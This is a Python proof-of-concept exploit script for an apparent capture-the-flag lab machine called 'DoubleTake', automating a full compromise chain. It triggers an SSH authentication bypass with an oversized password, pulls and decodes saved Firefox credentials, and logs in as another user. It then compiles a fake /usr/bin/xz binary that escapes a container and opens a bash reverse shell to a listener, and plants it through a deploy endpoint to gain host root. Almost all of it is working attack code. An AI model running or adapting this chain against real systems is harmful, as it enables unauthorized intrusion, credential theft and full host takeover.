#!/usr/bin/env python3
"""DoubleTake end-to-end PoC (authorized lab use only).

Reproduces: musl/OpenSSH auth bypass -> Firefox credential recovery ->
SSH as bob -> Docker archive decompression escape -> host root.

Secrets and flags are written to local files, never printed.
Usage: python3 doubletake-poc.py [target_ip] [listener_ip]
"""
import base64
import lzma
import re
import socket
import subprocess
import sys
import tarfile
import threading
import time
from pathlib import Path

import paramiko

TARGET = sys.argv[1] if len(sys.argv) > 1 else "10.129.185.229"
LISTENER = sys.argv[2] if len(sys.argv) > 2 else "10.10.16.14"
OUT = Path(__file__).resolve().parent
PORT = 4444
SHELL_DATA = bytearray()
READY = threading.Event()


def bypass_to_alpine() -> str:
    sock = socket.create_connection((TARGET, 22), timeout=20)
    transport = paramiko.Transport(sock)
    transport.start_client(timeout=20)
    print("[+] banner:", transport.remote_version)
    for attempt in (1, 2):
        try:
            transport.auth_password("alpine", "A" * 512)
            print(f"[+] SSH bypass accepted on attempt {attempt}")
            break
        except paramiko.ssh_exception.AuthenticationException:
            print(f"[-] attempt {attempt} rejected")
    else:
        raise SystemExit("[-] bypass did not trigger")
    channel = transport.open_session(timeout=20)
    channel.exec_command("cat ~/.mozilla/firefox/zentara.default/logins.json")
    data = channel.makefile("rb").read().decode(errors="replace")
    transport.close()
    return data


def recover_credentials(logins_json: str) -> tuple[str, str]:
    u = re.search(r'"encryptedUsername"\s*:\s*"([^"]+)"', logins_json)
    p = re.search(r'"encryptedPassword"\s*:\s*"([^"]+)"', logins_json)
    if not (u and p):
        raise SystemExit("[-] no saved logins found")
    user = base64.b64decode(u.group(1)).decode()
    password = base64.b64decode(p.group(1)).decode()
    print(f"[+] recovered lab credentials: user={user} password=<redacted>")
    return user, password


def ssh_as_bob(user: str, password: str) -> None:
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(TARGET, username=user, password=password, timeout=20,
                   look_for_keys=False, allow_agent=False)
    _, stdout, _ = client.exec_command("cat ~/user.txt", timeout=30)
    flag = stdout.read().decode(errors="replace").strip()
    (OUT / "doubletake_user_flag.txt").write_text(flag)
    print("[+] user shell verified; user flag saved locally (not printed)")
    client.close()


def catch_shell() -> None:
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    server.bind((LISTENER, PORT))
    server.listen(1)
    READY.set()
    conn, addr = server.accept()
    print("[+] host-root shell connected from", addr)
    time.sleep(3)
    conn.sendall(b"\nid; hostname; cat /root/root.txt; echo __DONE__\n")
    deadline = time.time() + 30
    while time.time() < deadline:
        conn.settimeout(3)
        try:
            chunk = conn.recv(65536)
            if not chunk:
                break
            SHELL_DATA.extend(chunk)
            if b"__DONE__" in SHELL_DATA:
                break
        except socket.timeout:
            conn.sendall(b"\n")
    conn.close()
    server.close()


def build_payloads() -> None:
    source = f"""#include <sys/mount.h>
#include <unistd.h>
int main(void) {{
    mount("proc", "/proc", "proc", 0, NULL);
    chroot("/proc/1/root");
    chdir("/");
    execl("/bin/bash", "bash", "-c",
          "bash -i >& /dev/tcp/{LISTENER}/{PORT} 0>&1", NULL);
    return 1;
}}
"""
    (OUT / "xzbinary.c").write_text(source)
    subprocess.run(["gcc", "-static", "-o", "xz", "xzbinary.c"], cwd=OUT, check=True)
    with tarfile.open(OUT / "plant.tar", "w") as tar:
        tar.add(OUT / "xz", arcname="usr/bin/xz")
    with lzma.open(OUT / "trigger.tar.xz", "wb") as lz:
        with tarfile.open(fileobj=lz, mode="w") as tar:
            info = tarfile.TarInfo("t")
            info.size = 2
            tar.addfile(info, __import__("io").BytesIO(b"x\n"))
    print("[+] payloads built: plant.tar, trigger.tar.xz")


def deploy(user: str, password: str, archive: str, workspace: str) -> None:
    result = subprocess.run(
        ["curl", "-s", "-u", f"{user}:{password}",
         "-F", f"archive=@{archive}", "-F", f"workspace={workspace}",
         f"http://{TARGET}/deploy"],
        cwd=OUT, capture_output=True, text=True, timeout=120)
    print(f"[+] deploy {archive} -> workspace={workspace}: HTTP response captured")


def main() -> None:
    logins = bypass_to_alpine()
    user, password = recover_credentials(logins)
    ssh_as_bob(user, password)
    build_payloads()

    listener = threading.Thread(target=catch_shell, daemon=True)
    listener.start()
    READY.wait(timeout=10)

    deploy(user, password, "plant.tar", "/")
    deploy(user, password, "trigger.tar.xz", "/workspace")
    listener.join(timeout=45)

    text = bytes(SHELL_DATA).decode(errors="replace")
    match = re.search(r"\b([0-9a-fA-F]{32})\b", text)
    if not match:
        raise SystemExit("[-] no root flag in shell output; inspect shell capture")
    (OUT / "doubletake_root_flag.txt").write_text(match.group(1))
    print("[+] host root verified:", "uid=0(root)" in text)
    print("[+] root flag saved locally (not printed)")


if __name__ == "__main__":
    main()
